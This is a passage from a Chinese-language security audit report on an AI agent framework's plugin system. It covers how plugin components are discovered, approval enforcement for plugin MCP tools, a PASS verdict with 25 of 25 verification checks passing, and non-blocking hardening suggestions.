- 插件组件（skills / modes / commands / recipes / post_hooks / mcp_servers）均在会话外发现：`SkillRegistry` / `ModeRegistry` / `SlashCommandRegistry` / `RecipeRegistry` / `PostHookStore` 构造时合并 `enabled_component_paths()`；插件 MCP 在 `server.py` 启动阶段（`:739-778`）挂载；未在会话中动态增删 `tools` 或改写 `messages` 前缀。
- 插件 MCP 工具策略在安装期与运行期两次强制为 `require_approval`，不会因清单声明 `auto` / `default` 而自动放行。
- 本次不跑 live，KV-Cache 静态前缀 0 击穿由 live 测试负责。

---

## 8. 结论与门禁建议

1. **最终结论：PASS**。P1 = 0；P2 = 3（P2-01 / P2-02 / P2-03 均已修复并经独立脚本复测关闭）；剩余 P3 = 0（脚本 observation 为空）。
2. **最终门禁数据**：`scripts/verify_v66_security.py --verbose` 实跑 **25 passed / 0 failed / 0 skipped / 0 observations，EXIT=0**；worktree 根目录与仓库根目录两种 cwd 结果一致；修复前后对比为首轮 `22 passed / 3 failed / EXIT=1` → 最终 `25 passed / 0 failed / EXIT=0`，原 22 项通过项无回归。
3. **回归门禁**：保留 `scripts/verify_v66_security.py` 作为 v0.66 插件包安全回归门禁；`--strict-p3` 可用于要求零 P3 observation 的发布门禁。
4. **后续加固（非阻塞，供参考）**：
   - 在 Linux CI 上补跑文件 symlink 子用例与 `plugins.json` 0o600 断言；
   - 为 `forge_agent/core/recipes.py:533` / `:559` 的 `verify_cmd` 运行期执行增加 `SecurityPolicyHook` 复核，形成安装期 + 运行期双保险；
   - 为插件升级 `force=True` 增加并发 / 中断恢复测试；
   - 为插件 `skills/*/scripts/` 等可执行资源在运行期的读取 / 执行路径补充专项审查；
   - 如后续放宽 `_EXTRA_HOOK_DENY_PATTERNS`，保持与 `hooks.py` `DENY_COMMAND_PATTERNS` 同步，并继续用本脚本的 7 个命令变体做回归。
